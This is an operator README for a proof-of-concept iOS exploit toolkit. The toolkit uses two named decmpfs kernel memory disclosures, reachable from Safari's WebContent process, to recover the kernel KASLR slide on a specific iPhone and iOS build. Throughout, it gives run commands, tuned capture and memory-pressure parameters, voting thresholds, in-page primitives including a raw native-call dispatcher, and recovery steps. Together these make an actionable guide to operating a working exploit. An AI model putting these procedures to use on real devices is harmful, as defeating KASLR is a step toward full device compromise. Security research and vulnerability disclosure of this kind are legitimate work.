# KASLR slide recovery — current operator notes

**CVE-2026-132470** (LZFSE/LZVN, default) and **CVE-2026-113910**
(LZBITMAP, opt-in via `--bug lzbitmap`) — `libcompression` /
`AppleFSCompressionTypeZlib` freed-page kernel memory disclosures via
`com.apple.decmpfs` (fixed in iOS 27.3 and 27.2 respectively; iOS 27.0/24A437
is in range for both). This is a proof of concept for the WebContent-reachable
KASLR leak only; it does not provide kernel read/write or a jailbreak chain.
The authoritative external reports are Apple's iOS 27.3 and 27.2 advisories
and the public PoCs credited to @ecc521.

This is the actionable reference for recovering the current-boot kernel KASLR
slide from the held WebContent page on Air (`iPhone18,4`, iOS 27.0 / 24A437,
kernelcache UUID `A5A62616-FA9C-337E-9C97-41BB2D427C63`).

## Quick start

```bash
./pwn kaslr --plan                  # dry-run: print config/actions, no device calls
./pwn kaslr                         # default: current boot -> hold -> slide -> hold
./pwn kaslr --plan --bug lzbitmap   # dry-run with LZBITMAP (CVE-2026-113910) mode
./pwn kaslr --bug lzbitmap          # capture using the LZBITMAP disclosure
```

## Decmpfs modes

`./pwn kaslr` defaults to the original LZFSE trigger. `--bug lzbitmap` selects
the independent LZBITMAP decoder disclosure instead (same inline decmpfs/UPL
page path, same host voter and publish logic):

| Mode (`--bug`) | CVE | Type | Xattr | Analysis plain | Fix |
|---|---|---|---|---|---|
| `lzfse` (default) | CVE-2026-132470 | 11 (LZFSE/LZVN) | 58-byte `bvxn` | 698-byte prefix | iOS 27.3 |
| `lzbitmap` | CVE-2026-113910 | 13 (LZBITMAP) | 370-byte `ZBM\x09` period 0 | 0 (all stale-page bytes) | iOS 27.2 |

Both are live on 27.0/24A437. On 27.2 LZBITMAP is fixed while LZFSE remains;
on 27.3 both are fixed. Host voting, kernelcache selection, and slide publish
are unchanged. Kernel-lab/in-page API uses `opts.mode` (`"lzfse"` or
`"lzbitmap"`); the Halfboard Kernel app has a memory-only Bug/decoder dropdown
that defaults to `LZFSE (CVE-2026-132470)`. A published slide record includes
`xattrMode`/`cve`; the Chain Status widget footer shows
`<MODE> <votes>:<runner-up> · installed <N> calls` (for example
`LZBITMAP 16:6 · installed 73 calls`), while the Kernel slide panel shows the
full mode/CVE plus votes/runner-up. LZBITMAP mode was live-validated on Air on
2026-12-29 (HOLD_OK, slide recovered; boot-specific, never reuse a slide
across boots).

The browser candidate cache is generated on demand into the git-ignored
`data/kaslr_slide_data.js` (served at `/kaslr_slide_data.js`):

```bash
python3 tools/gen_kaslr_slide_data.py
```

Default `./pwn kaslr` behavior:

1. **No initial reboot.** Uses the current boot.
2. Reuses a healthy existing `:8443` server, and reuses an existing held page
   when its boot/S/hold marker are still valid.
3. Otherwise runs recovery on the current boot to acquire a fresh hold.
4. Runs fresh-file `fresh_churn` capture replicates, votes on the host, and
   verifies boot/S/hold before publishing with `window.setKaslrSlide`.
5. On a verified slide, **holds the page/slide and stays alive** (`KASLR HOLD`)
   without rebooting.
6. If the current boot fails (`D_ZERO`, `BOOT_MISMATCH`, `HOLD_FAILED`, or no
   slide), logs the result and rerolls/reboots to retry. Bound with
   `--max-cycles N` or `--max-bad-boots N`.

Useful options:

```text
--bug lzfse|lzbitmap     decmpfs disclosure to use (default lzfse / CVE-2026-132470; lzbitmap / CVE-2026-113910)
--overnight              old reboot-per-boot loop (do not hold slide)
--no-hold                exit after a verified publish instead of holding
--max-cycles N           bound recovery attempts/boot cycles
--max-bad-boots N        stop cleanly after N failed boots
--replicates-per-boot N  fresh-hold replicates per good boot (default 5)
--max-samples N          fresh_churn maxSamples (default 220, max 300)
--pace-ms N              draw pace in ms (default 100)
--cleanup / --no-cleanup post-run bounded ncpress* sweep (default on)
--hold-attempts N        recover retries per boot (default 2)
--recover-timeout S      recover attempt timeout (default 300s)
--kernelcache PATH       explicit kernelcache override (skips auto-fetch)
--no-fetch               fail if cache missing/invalid (no auto-download)
--force-fetch            re-download pinned kernelcache into cache
--udid UDID              device UDID (default W18_UDID or built-in Air UDID)
```

## Preconditions and safety checks

Before driving or restarting anything:

- Confirm the current `BootSessionID` and current-boot `S`
  (`./pwn status`, `pymobiledevice3 lockdown get --udid <UDID> "" BootSessionID`,
  or `sys.status().S`). Never reuse a slide or `S` from a previous boot.
- Confirm the held page is live: `w18status=ready`, `window.__pg.g === 1`,
  `window.sys.kaslr` present, Halfboard iframe present, and `window.__pg.S`
  matches `sys.status().S`.
- Confirm the hold marker exists:
  `data/state/recovery-HOLD-OK.json` (and/or `.txt`).
- Check free disk: `sys.statfs(containerPath().root + "/tmp")`; abort pressure
  below **8 GiB** bfree. Truncate pressure/temp files to <=1 MiB after runs.
- Kernelcache for voting: auto-fetched/verified at
  `tmp/kernelcache/24A437/kernelcache.release.d23.decompressed`
  (exact iPhone18,4 / iOS 27.0 / 24A437 image; decompressed SHA-256
  `55e83b2d63dacd10536c62f5d45e9c53489eaf003b7f6df7477b2eb3e9a62037`,
  kernel UUID `A5A62616-FA9C-337E-9C97-41BB2D427C63`). On first use,
  `tools/kernelcache_fetch.py` downloads only the ~23.5 MB
  `kernelcache.release.d23` ZIP64 member from Apple's IPSW via HTTP Range,
  decompresses it, verifies size/SHA-256/UUID, and caches it under `tmp/`.
  Override with `--kernelcache PATH` or `OVERNIGHT_KC`; `--no-fetch` fails if
  the cache is missing/invalid; `--force-fetch` re-downloads. Do not substitute
  the legacy `kernelcache.release.v54` (iPhone18,2 / 27.0.1 / 24A446); it shares
  the UUID but is a different kernel image.
- `./pwn` prefers `$HOME/ios/.venv/bin/python3` when present (else `python3`)
  and exports `PY` so WebInspector helpers use the same interpreter.
- **Do not restart a live `./pwn kaslr`/`./pwn kaslr` process without checking
  for `KASLR HOLD`** (`tmp/overnight_kaslr/slides.jsonl`, screen output). Once
  published, the process holds the page/slide; killing it loses the hold.
- Never `location.reload()` a held chain page to refresh it: it can leave a
  live chain URL without `window.sys`, which recovery's pre-open proof accepts
  as `HOLD_OK` without restoring a usable page.

## What the pipeline does

1. **Recovery hold** — runs `./pwn recover --attach-server <base> --no-probe
   --once --clear-hold --d-zero-grace-s 2 --d-zero-reloads 0` with
   `W18_OPEN_MODE=eval` in the recover env (explicit recovery opt-in; default
   driver open remains `hid`). Verdicts are classified as `HOLD_OK`, `D_ZERO`,
   `BOOT_MISMATCH`, `RELOAD`, `BUSY`, `TIMEOUT`, or `OTHER`.
2. **Capture** — runs `tools/kaslr_fresh_exp.js` on the held page through
   `tools/w18eval_poll.py` with:
   `maxSamples=220`, `paceMs=100`, `pressureCalls=18`, `pressureBufMB=8`,
   `callsPerPressureFile=2`, `workers=120`, `workerIdleMs=1500`,
   `waitAfterChurnMs=6000`, `fastFresh=true`, `keepPressure=false`,
   `stopOnChain=true`, `captureHex=true`, `captureKptr=8`,
   `cleanKptrAlert=4`, `expectedS=<current S>`.
3. **Host vote** — `tools/kaslr_slide_host.py <kernelcache> --words <file>
   --data --json` builds `__TEXT_EXEC` call-return candidates plus
   chained-fixup data-pointer candidates, verifies the kernelcache UUID, and
   requires a decisive result: `best >= 4` and
   `(runner_up == 0 || best >= 2*runner_up || best >= 6)`.
4. **Publish** — immediately before publish it re-checks boot, page `S`, and
   hold marker, then calls `window.setKaslrSlide` on the parent and Halfboard
   iframe with numeric `slide`, `votes`, `runnerUpVotes`, `runnerUpSlide`,
   `boot`, `wordCount`, `chainCount`, `xattrMode`, `cve`. It verifies the
   widget/iframe/parent values and that the boot did not change.
5. **Between replicates** — reuses the still-held page for one more replicate
   (default cap `OVERNIGHT_REPLICATES_PER_PAGE=2`), then refreshes with
   `blank -> same-boot recover --clear-hold` with retries. It does not reboot
   until the attempt has failed.

State/logs:

- `tmp/overnight_kaslr/stats.jsonl` — per-attempt and per-page records with
  timings (`boot_seconds`, `hold_seconds`, `page_ready_seconds`,
  `capture_seconds`, `vote_seconds`, `publish_seconds`, `total_seconds`),
  capture stats, votes, and publish verification.
- `tmp/overnight_kaslr/slides.jsonl` — published slide records.
- `tmp/overnight_kaslr/summary.json` — aggregate hit rates and timing stats.
- `tmp/overnight_kaslr/overnight.log`, `recover.log`, `server.log`.
- `data/logs/pwn-air.log`, `data/state/recovery.json`,
  `data/state/recovery-HOLD-OK.json`.

## Expected reliability and timing

- **Boot landing is the bottleneck.** In the overnight sample, only ~7% of
  boots produced a good hold; most failed boots ended `D_ZERO` (D=0x0).
  Expect many reboots/attempts per slide. Current-boot runs also produced
  good holds that missed capture and were retried.
- Typical timings: boot/reboot ~45 s; hold recovery ~75–90 s; capture
  ~31–45 s for 220 samples; vote ~2.7 s; publish ~10 s; successful cycle
  ~190–200 s, failed boot ~2.2 min.
- Capture is stochastic. Hits have been seen early (samples 22–36), mid
  (sample 94–97), and late (sample 217). A miss may have `kptrMax=0–1` /
  `chainPages=0`; retry on a refreshed page/boot. Use `--max-samples 300` when
  time allows.
- Fresh-file draws are required; same-file reuse is head-locked/LIFO and
  gives byte-identical draws.
- Known historical slides (`0x44228000`, `0x33d48000`, `0x44184000`,
  `0x41b98000`, `0x49834000`, `0x34d1c000`) are strictly boot-specific and
  must never be reused on a different boot.

## Manual/console primitives

The Halfboard **Kernel** app is a manual debug lab; it does not auto-hunt,
auto-run, or use web storage. The full primitives remain available from the
held page / Web Inspector:

- `window.sys.kaslr.gates()` — B2/slot gate status.
- `window.sys.kaslr.containerPath()` — PluginKit container root.
- `window.sys.kaslr.openSession({prefix})` / `sampleOn(sess, opts)` —
  reusable-session decmpfs sample (head-locked LIFO; diagnostics).
- `window.sys.kaslr.one({unlink:true, returnBytes:true, mode:"lzfse"|"lzbitmap"})`
  — fresh temp-file decmpfs sample (xattr + UF_COMPRESSED + fstat + pread +
  analyze); mode defaults to `lzfse`.
- `window.sys.kaslr.analyze(view, opts)` — foreign bytes, `0xfffffe` frame
  chains, `bandLos`; `opts.mode` sets `plain` (698 for lzfse, 0 for lzbitmap).
- `window.sys.kaslr.run(n, {maxMs, keep:true, mode:"lzfse"|"lzbitmap"})` —
  reused-session batch.
- `window.sys.kaslr.ftruncateFd(fd,1)` / `truncatePath(path,1)` — shrink
  pressure/temp files (unlink is sandbox-denied `EPERM`).
- `window.sys.errno()` / `sys.errnoName(n)` — static libsystem `_errno`
  after failed B2 syscall calls.
- `window.sys.b2.call(...)` — raw x0–x5 native-call dispatcher.
- `window.setKaslrSlide({slide:<number>, votes, runnerUpVotes,
  runnerUpSlide, boot, wordCount, chainCount, xattrMode:"lzfse"|"lzbitmap",
  cve:"CVE-2026-132470"|"CVE-2026-113910"})` — numeric slide, memory only;
  updates parent/iframe widget immediately and shows mode/CVE when supplied.

### In-page "Derive KASLR slide"

**Currently hidden:** the Derive KASLR slide section is wrapped in an HTML
comment in `renderKernel` while the outer-loop `./pwn kaslr` path is the
working hunt. The wiring below remains in the file for later re-examination.

When enabled, the Kernel lab has an explicit green **Derive KASLR slide**
button (with a memory-only collected-word count and **Clear collected words**
button).
**Run one debug leak draw** is a single debug draw, not the hunt. Nothing
runs on page load or open; on an explicit Derive click, candidate data is
never loaded before words exist:

- **Word source** (memory only, never persisted): chain-return low-32 words
  collected from Halfboard's manual leak/session results
  (`sys.kaslr.one` / `sampleOn`, when `chainDetails`/`links` are present),
  plus any existing `window.__kasFresh.chainDetails/links` and/or
  `window.__kasAllWords` on the held page.
- **Fresh-chain hunt on demand**: if the word bag is empty on an explicit
  Derive click, it lazy-loads `/tools/kaslr_fresh_exp.js` and runs the
  fresh-file hunt in memory (up to 300 fresh draws, pressure/workers, up to
  2 attempts) with progress in the derive status/out log, collecting any
  `chainDetails` links into the word bag before proceeding. A miss reports
  `refused: fresh chain hunt found no chain-return words` and never loads
  candidate data or publishes.
- **Baseline gate**: requires a live hosted page with usable
  `window.sys.kaslr`, `w18status=ready`, `__pg.g===1`, valid nonzero `S`, and
  at least one collected word. Standalone demo refuses with a clear message
  (no held baseline) and never loads hunt or candidate data.
- **Lazy data + metadata**: on click only after words exist, loads
  `/kaslr_slide_data.js` (generated `data/kaslr_slide_data.js` cache) and
  verifies the exact 24A437 d23 metadata:
  UUID `A5A62616-FA9C-337E-9C97-41BB2D427C63`, encoding
  `delta-varint-gzip-base64`, `slide_align=0x4000`, `nslides=262144`,
  `candidate_count=875601`, `pointer_count=141368`,
  `text_exec_base=0xfffffe00084b0000`. Any mismatch fails closed.
- **Decode + vote**: decodes text + data-pointer candidates into flat
  `Uint32Array` low-14-bit buckets with an offset table, votes the low 32 bits
  of all collected words (host algorithm parity), reports top candidates,
  votes, runner-up and decisive/not, and releases decoded bucket refs after
  the vote.
- **Publish gate**: publishes via `window.setKaslrSlide({slide, votes,
  runnerUpVotes, runnerUpSlide, boot, wordCount, chainCount})` (numeric
  slide, no `dsc`, memory only) only when the vote is decisive
  (`best >= 4 && (runner_up == 0 || best >= 2*runner_up || best >= 6)`) and
  boot matches the current page boot (fresh `/status` `boot_session` is
  authoritative and syncs stale cached `bootState`/`lastStatus`; missing
  `boot_session`, a conflicting live source, or a boot change during derive
  refuses publish). Misses and non-decisive votes report an explicit
  stochastic/refused message and never publish.

The authoritative host voter remains `tools/kaslr_slide_host.py` (browser
candidate cache: git-ignored `data/kaslr_slide_data.js`, generated by
`tools/gen_kaslr_slide_data.py` and served at `/kaslr_slide_data.js`).

## Caveats / known limits

- WebContent workers cost ~2.5 MB/thread; feasible burst ~300–400. Validated
  shape is 18 pressure calls / 120 workers; do not stack 240 workers with a
  large JS hold.
- `fresh_churn` footprint accumulates (~700 MB/run). Repeated runs on one held
  page can reload Safari and lose the hold. The orchestrator caps same-page
  reuse at 2 and then refreshes the page.
- Cleanup runs after a capture, not before; each `truncatePath` is B2 work and
  inflates footprint. Verify the hold is still ready after cleanup.
- `stack_collect()` only runs when pageout scan is active; clean inactive
  cache can swallow pressure without dipping free pages. Dirty/compressor
  pressure and timing matter.
- Larger decmpfs `uncompressed_size` (>0x10000) makes `fstat.size` change but
  `pread` returns 0; only 0x10000 works on this build.
- Recovery's pre-open global proof can accept a live chain URL even if the
  page lacks usable `window.sys` (`PROOF_STALE` guards hold proof; the
  orchestrator verifies `page_matches` before capture/publish). If a held page
  reloads to a failed `D=0x0` chain, recover may need a clean restart: stop the
  stuck recover process, `pkill` Safari + WebContent, then
  `./pwn recover --clear-hold` (eval open opt-in), verify `g=1`, current `S`,
  `sys.kaslr`, and the marker.
- Do not reboot, kill the user’s screen/process, or disturb an active hold
  unnecessarily. Preserve a verified hold; only reroll after a failed attempt.

## Key files

- `pwn`, `pwn_cli.py`, `pwn_foreground.py`, `pwn_backend_air.py`,
  `pwn_pagestate.py`, `pwn_preflight.py` — CLI/recovery/backend.
- `tools/overnight_kaslr.py` — host orchestrator behind `./pwn kaslr`.
- `tools/kaslr_fresh_exp.js` — in-page fresh-file `fresh_churn` harness.
- `tools/w18eval.py`, `tools/w18eval_poll.py` — single-shot and persistent
  WebInspector eval/start+poll helpers.
- `tools/kaslr_slide_host.py` — authoritative host voter.
- `tools/kernelcache_fetch.py` — pinned 24A437 kernelcache resolver/auto-fetch
  (`tmp/kernelcache/24A437/...`; `--kernelcache`/`OVERNIGHT_KC` override).
- `tools/gen_kaslr_slide_data.py` — generates the git-ignored browser
  candidate cache `data/kaslr_slide_data.js` from the exact d23 kernelcache.
- `tools/halfboard.html`, `tools/halfboard_inject.js`,
  `tools/sys_extras_inject.js`, `native-call/sys_extras.js` — Kernel lab and
  `sys.kaslr` primitives.
- `tools/vphone_kaslr_*`, `tools/kaslr_oneshot*` — auxiliary vPhone/one-shot
  diagnostic tools (not used by `./pwn kaslr`).
- Tests: `tests/test_overnight_kaslr.py`, `tests/test_kaslr_analyze.js`,
  `tests/test_kaslr_ui.js`, `tests/test_pwn_preflight.py`,
  `tests/test_pwn_noautomation.py`, `tests/halfboard_validate.js`.
